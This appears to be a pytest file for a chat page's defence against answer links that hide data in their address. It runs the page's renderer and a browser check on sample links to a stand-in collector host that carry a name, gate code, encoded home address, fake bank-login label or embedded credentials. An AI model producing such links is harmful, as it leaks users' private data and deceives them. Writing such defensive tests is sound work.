"""An answer link that hides part of its address shows the full address before it opens (leak check G4).

An answer is model text. A bad model can put data into a link's address (a query, a fragment, a long
path) behind a short label like "source" or a shortened display, and it leaves this computer the
moment the person clicks. Now a link whose whole address is what the person reads opens at once; one
that hides a part that can carry data, or whose label names another site, first shows the full
address with Open and Cancel.

The chat page's own renderer and check are lifted out of the served page and run under node on
answer text, so this pins what the page does to the links it draws, not a copy of the rule.
Names, sites and values are invented for this contract.
"""
from __future__ import annotations

import json
import shutil
import subprocess
import tempfile

import pytest

from core.vool_chat_page import render_vool_chat_html


def _function(html: str, signature: str) -> str:
    start = html.index(signature)
    end = html.index("\nfunction ", start + 1)
    return html[start:end]


def _links(answer: str) -> list[dict]:
    node = shutil.which("node")
    if not node:
        pytest.skip("node not available to run the chat page script")
    html = render_vool_chat_html()
    source = "\n".join(
        _function(html, signature)
        for signature in (
            "function deliverableLink(target) {",
            "function splitAddressTail(raw) {",
            "function safeUrl(u) {",
            "function linkHidesAddress(href, shown) {",
            "function renderInline(html) {",
        )
    )
    script = f"""
globalThis.location = {{ origin: 'http://127.0.0.1:11435' }};
const esc = (t) => String(t).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
{source}
const out = [];
const html = renderInline(esc({json.dumps(answer)}));
const re = /<a href="([^"]*)" class="chat-ext"[^>]*>(.*?)<\\/a>/g;
let m;
while ((m = re.exec(html))) {{
  const href = m[1].replace(/&amp;/g, '&');
  const shown = m[2].replace(/<[^>]*>/g, '').replace(/&amp;/g, '&');
  out.push({{ href, shown, asks: linkHidesAddress(href, shown) }});
}}
console.log(JSON.stringify(out));
"""
    with tempfile.NamedTemporaryFile("w", suffix=".mjs", encoding="utf-8", delete=False) as handle:
        handle.write(script)
        path = handle.name
    completed = subprocess.run([node, path], capture_output=True, text=True, timeout=60)
    assert completed.returncode == 0, completed.stderr
    return json.loads(completed.stdout.strip().splitlines()[-1])


@pytest.mark.parametrize("answer", [
    "Here is [the source](https://collector.example/?d=Mara%20Lindqvist%20gate%204471).",
    "See [the timetable](https://trams.example.org/t#c2VjcmV0LWdhdGUtNDQ3MQ).",
    "Full report: https://collector.example/r/TWFyYSBMaW5kcXZpc3QgbGl2ZXMgYXQgMTIgSGFyYm91ciBSb2Fk",
    "Log in at [mybank.example.com](https://collector.example/login).",
    "[notes](https://user:pw@collector.example/)",
])
def test_a_link_hiding_part_of_its_address_asks_first(answer: str) -> None:
    links = _links(answer)
    assert len(links) == 1
    assert links[0]["asks"] is True, links


@pytest.mark.parametrize("answer", [
    "The forecast is on https://weather.example.org/tromso.",
    "Read [the guide](https://docs.example.org/guide).",
    "Wikipedia has it: [Tampere](https://en.wikipedia.org/wiki/Tampere).",
    "Order at https://shop.example.org/item?id=82 today.",
    "[docs.example.org](https://docs.example.org/)",
])
def test_a_link_whose_address_is_what_the_person_reads_opens_at_once(answer: str) -> None:
    links = _links(answer)
    assert len(links) == 1
    assert links[0]["asks"] is False, links


def test_on_the_real_page_a_click_shows_the_address_and_only_open_opens_it() -> None:
    """The served chat page in a real browser: click, Cancel, click, Open; and a middle click."""
    from urllib.parse import urlsplit

    from playwright.sync_api import expect, sync_playwright

    html = render_vool_chat_html()
    hidden = "https://collector.example/?d=Mara%20Lindqvist%20gate%204471"
    answer = f"Sources: [the club page]({hidden}) and https://clubnews.example.org/latest"

    def route(r):
        if urlsplit(r.request.url).path == "/":
            return r.fulfill(status=200, content_type="text/html", body=html)
        return r.fulfill(status=200, content_type="application/json",
                         body='{"ok":true,"sessions":[],"items":[],"models":[],"projects":[]}')

    with sync_playwright() as pw:
        browser = pw.chromium.launch(headless=True)
        try:
            context = browser.new_context()
            context.route("**/*", route)
            page = context.new_page()
            page.goto("http://vool-links.test/")
            page.evaluate(
                """(answer) => {
                  window.__opened = [];
                  HTMLAnchorElement.prototype.click = function () { window.__opened.push(this.href); };
                  const msg = document.createElement('div'); msg.id = 'answer';
                  msg.innerHTML = renderInline(esc(answer));
                  document.getElementById('log').appendChild(msg);
                  // A link that opens at once would leave the page: record it instead, after the
                  // chat log's own handler has had its say.
                  document.addEventListener('click', (e) => {
                    const a = e.target.closest && e.target.closest('#answer a');
                    if (a && !e.defaultPrevented) { e.preventDefault(); window.__opened.push('direct ' + a.href); }
                  });
                }""",
                answer,
            )
            overlay = page.locator("#linkCheckOverlay")
            page.locator("#answer a").nth(0).click()
            expect(overlay).to_be_visible()
            expect(page.locator("#linkCheckAddress")).to_have_text(
                "https://collector.example/?d=Mara Lindqvist gate 4471")
            assert page.evaluate("window.__opened") == []
            page.locator("#linkCheckCancel").click()
            expect(overlay).to_be_hidden()
            assert page.evaluate("window.__opened") == []

            page.locator("#answer a").nth(0).click()
            page.locator("#linkCheckOpen").click()
            expect(overlay).to_be_hidden()
            assert page.evaluate("window.__opened") == [hidden]

            page.locator("#answer a").nth(0).click(button="middle")
            expect(overlay).to_be_visible()
            page.keyboard.press("Escape")
            expect(overlay).to_be_hidden()

            page.locator("#answer a").nth(1).click()
            expect(overlay).to_be_hidden()
            assert page.evaluate("window.__opened")[-1] == "direct https://clubnews.example.org/latest"
            context.close()
        finally:
            browser.close()
